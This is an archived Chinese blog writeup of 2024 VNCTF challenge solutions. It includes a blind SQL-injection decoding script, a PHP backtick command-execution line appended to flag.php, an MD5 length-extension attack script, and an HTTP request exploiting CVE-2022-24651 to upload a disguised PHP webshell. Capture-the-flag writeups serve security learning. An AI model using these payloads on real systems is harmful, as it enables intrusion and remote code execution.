---
title: 2024 VNCTF Writeup
author: nvme0n1p
blog_name: 溴化锂的笔记本
blog_url: https://nvme0n1p.dev/
source_url: https://nvme0n1p.dev/posts/2024-vnctf-wp
published_at: '2024-02-17'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- 技术
- 题解
summary: 诶怎么一不留神就成榜二了（
license: 版权归原作者所有
content_hash: sha256:95a9432390ba701b4e1d04fc235fbf0ca2294fb4bcea714b7606ec590548659b
---

> **原文标题**：2024 VNCTF Writeup
> **作者 / 博客**：nvme0n1p（[溴化锂的笔记本](https://nvme0n1p.dev/)）
> **原文链接**：<https://nvme0n1p.dev/posts/2024-vnctf-wp>
> **发布日期**：2024-02-17 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## Misc

#### 1.sqlshark

wireshark导出所有http包为json。然后写个脚本筛选即可。

```python
from json import *
r = loads(open("res.json","r",encoding="utf-8").read())
res = []
for i in range(0,len(r),2):
    t = list(r[i]["_source"]["layers"]["urlencoded-form"].keys())[-1]
    if "correct" not in list(r[i+1]["_source"]["layers"]["data-text-lines"].keys())[-1]:
        if "if(((((ord(substr((select(group_concat(password))from(users)) from" in r[i]["_source"]["layers"]["urlencoded-form"][t]["urlencoded-form.value"].lower():
            res.append(r[i]["_source"]["layers"]["urlencoded-form"][t]["urlencoded-form.value"].lower()
                        .replace("any'/**/or/**/(if(((((ord(substr((select(group_concat(password))from(users)) from ","")
                        .replace("))),1,0))#","").replace(" for 1))))in(",","))

for i in res:
    i = i.split(",")
    print(chr(int(i[-1])),end="")
```

#### 2.OnlyLocalSql

ssh连上。

```bash
cd /var/www/html
cat << EOF >> flag.php
<?php echo `ls /f*`;
EOF
curl http://localhost:80
```

即可。

也可以加个ssh -L 转发到本地但是没必要（）

#### 3.LearnOpenGL

~~感觉我的是非预期啊~~

shaders包中，去掉`sprite`和`particle`然后打开就能直接看到了（）

#### 4.ez_msb

249=>11111001。

数据在第二位放着。主要问题是msb。并不是很想用python写一个实现出来于是直接用了GNU Radio Companion

![](./images/01.webp)

#### 5.问卷调查

下次还填非常简单。

### Crypto

#### 1.SignAhead

md5长度扩展攻击。

hashpump编译不起然后找到了[另外一个](https://github.com/viensea1106/hash-length-extension)

```python
from pwn import *
import HashTools
context.log_level = 'info'
P = remote("manqiu.top",20924)
md5 = HashTools.MD5()
for i in range(100):
    P.readline()
    msg = bytes.fromhex(P.readline().decode().split(":")[1].strip())
    print("[*] msg:",msg)
    sign =  P.readline().decode().split(":")[1].strip()
    print("[*] sign:",sign)

    md5 = HashTools.MD5()
    P.readline()
    nmsg , nsign = md5.extension(32,msg,b"233",signature=sign)
    print("[*] nmsg:",nmsg.hex())
    print("[*] nsign:",nsign)
    P.sendlineafter(b": ",nmsg.hex().encode())
    P.sendlineafter(b": ",nsign.encode())
    print(P.readline())

print(P.recvline())
P.close()
```

#### 2.basiccry

传进去一个超递增/递减序列然后可以直接得到某一行的值。

```python
from pwn import *

context.log_level = 'info'
P = remote("manqiu.top",21175)
r = "".join(str(i)+"," for i in [2**i for i in range(255,-1,-1)]).encode()
r = r[:-1]
P.sendlineafter(b":",r)
cc = []
for i in range(256):
    l = []
    v = (P.recvline().decode().strip('\n')).strip().strip('[]').split(' ')
    for _ in v:
        if(_=='1' or _=='0'):
            l.append(int(_))
    cc.append(l)
l = []
v = (P.recvline().decode().strip('\n')).strip('()').split(',')
v = [int(i) for i in v]
P.close()

l = []
r = 2**255
d = v[0]
r = 2**255
ans = ""
while r != 0:
    if d >= r:
        d -= r
        ans += "1"
    else:
        ans += "0"
    r //= 2
cc = list(cc[0])
for i in range(len(cc)):
    cc[i] -= int(ans[i])
    cc[i] = cc[i] % 2
for i in range(0,len(list(cc)),8):
    print(chr(int("".join(map(str,list(cc[i:i+8]))),2)),end="")
```

### Web

#### 1.Checkin

直接F12然后在game.js中发现变量`_0x3d9d`。

#### 2.TrySent

[CVE-2022-24651](https://blog.hanayuzu.top/articles/37dacab4.html)

```
POST /user/upload/upload HTTP/1.1
Host: target.com
Cookie: PHPSESSID=7901b5229557c94bad46e16af23a3728
Content-Length: 894
Sec-Ch-Ua: " Not;A Brand";v="99", "Google Chrome";v="97", "Chromium";v="97"
Sec-Ch-Ua-Mobile: ?0
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/97.0.4692.99 Safari/537.36
Sec-Ch-Ua-Platform: "Windows"
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryrhx2kYAMYDqoTThz
Accept: */*
Origin: https://info.ziwugu.vip/
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://target.com/user/upload/index?name=icon&type=image&limit=1
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,ja-CN;q=0.8,ja;q=0.7,en;q=0.6
Connection: close

------WebKitFormBoundaryrhx2kYAMYDqoTThz
Content-Disposition: form-data; name="id"

WU_FILE_0
------WebKitFormBoundaryrhx2kYAMYDqoTThz
Content-Disposition: form-data; name="name"

test.jpg
------WebKitFormBoundaryrhx2kYAMYDqoTThz
Content-Disposition: form-data; name="type"

image/jpeg
------WebKitFormBoundaryrhx2kYAMYDqoTThz
Content-Disposition: form-data; name="lastModifiedDate"

Wed Jul 21 2021 18:15:25 GMT+0800 (中国标准时间)
------WebKitFormBoundaryrhx2kYAMYDqoTThz
Content-Disposition: form-data; name="size"

164264
------WebKitFormBoundaryrhx2kYAMYDqoTThz
Content-Disposition: form-data; name="file"; filename="test.php"
Content-Type: image/jpeg

JFIF
<?php RCE;?>

------WebKitFormBoundaryrhx2kYAMYDqoTThz--
```

#### 3.codefever_again

<https://github.com/PGYER/codefever/issues/140>
